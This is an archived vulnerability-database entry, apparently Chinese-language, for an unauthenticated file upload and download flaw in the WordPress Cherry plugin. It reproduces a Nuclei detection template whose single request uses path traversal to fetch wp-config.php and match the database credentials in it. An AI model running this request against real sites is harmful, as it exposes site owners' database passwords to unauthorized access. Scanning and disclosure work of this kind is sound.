---
title: 'cherry-lfi: WordPress Cherry < 1.2.7 - Unauthenticated Arbitrary File Upload and Download'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Cherry
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/cherry-lfi.yaml
biupoc_url: https://poc.biu.life/ti/coyXJh1bPAeRJf2VkUzup1sUfl4056PyvQcIV1nAb_IRhbpTY1bWt744WmrWTnr4izHjMA49xt6KCCMz9vejvNRP024OgcoL-SHRKXTs-8_icgy8ltLOfjYICID3Of_3suLXIJpdxvVWGA
references:
- https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/cherry-plugin/cherry-plugin-127-arbitrary-file-upload
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/cherry-file-download.yaml
- https://vulners.com/wpexploit/WPEX-ID:90034817-DEE7-40C9-80A2-1F1CD1D033EE
- https://support.alertlogic.com/hc/en-us/articles/115003048083-WordPress-CMS-Cherry-Plugin-Arbitrary-File-Upload-RCE
- https://fortiguard.fortinet.com/encyclopedia/ips/48862
- https://www.pluginvulnerabilities.com/2016/06/22/old-vulnerability-report-arbitrary-file-viewing-vulnerability-in-cherry-plugin/
- https://github.com/CherryFramework/cherry-plugin/issues/6
- https://wpscan.com/plugin/cherry-plugin/
---

# cherry-lfi: WordPress Cherry < 1.2.7 - Unauthenticated Arbitrary File Upload and Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/coyXJh1bPAeRJf2VkUzup1sUfl4056PyvQcIV1nAb_IRhbpTY1bWt744WmrWTnr4izHjMA49xt6KCCMz9vejvNRP024OgcoL-SHRKXTs-8_icgy8ltLOfjYICID3Of_3suLXIJpdxvVWGA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Cherry
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress plugin Cherry < 1.2.7 has a vulnerability which enables an attacker to upload files directly to the server. This could result in attacker uploading backdoor shell scripts or downloading the wp-config.php file.

## PoC

```yaml
id: cherry-lfi

info:
  name: WordPress Cherry < 1.2.7 - Unauthenticated Arbitrary File Upload and Download
  author: dhiyaneshDK
  severity: high
  description: WordPress plugin Cherry < 1.2.7 has a vulnerability which enables an attacker to upload files directly to the server. This could result in attacker uploading backdoor shell scripts or downloading the wp-config.php file.
  reference:
    - https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee
    - https://support.alertlogic.com/hc/en-us/articles/115003048083-06-19-17-WordPress-CMS-Cherry-Plugin-Arbitrary-File-Upload-RCE
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wpscan,wordpress,wp-plugin,lfi,wp,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/cherry-plugin/admin/import-export/download-content.php?file=../../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022042df28ed2f30450a6081e23586cc03859a91a4d2303b3bcc7516adcccedb68a6022100bcd7a0938548db94ed29ab84213cdf5e9dfe1671f61e6b5a7a009bb3c83609ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cherry-lfi-wordpress-cherry-1-2-7-unauthenticated-arbitrary-file-upload-and-download.yaml`](../../pocs/2025/2025_cherry-lfi-wordpress-cherry-1-2-7-unauthenticated-arbitrary-file-upload-and-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/cherry-lfi.yaml
- https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/cherry-plugin/cherry-plugin-127-arbitrary-file-upload
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/cherry-file-download.yaml
- https://vulners.com/wpexploit/WPEX-ID:90034817-DEE7-40C9-80A2-1F1CD1D033EE
- https://support.alertlogic.com/hc/en-us/articles/115003048083-WordPress-CMS-Cherry-Plugin-Arbitrary-File-Upload-RCE
- https://fortiguard.fortinet.com/encyclopedia/ips/48862
- https://www.pluginvulnerabilities.com/2016/06/22/old-vulnerability-report-arbitrary-file-viewing-vulnerability-in-cherry-plugin/
- https://github.com/CherryFramework/cherry-plugin/issues/6
- https://wpscan.com/plugin/cherry-plugin/
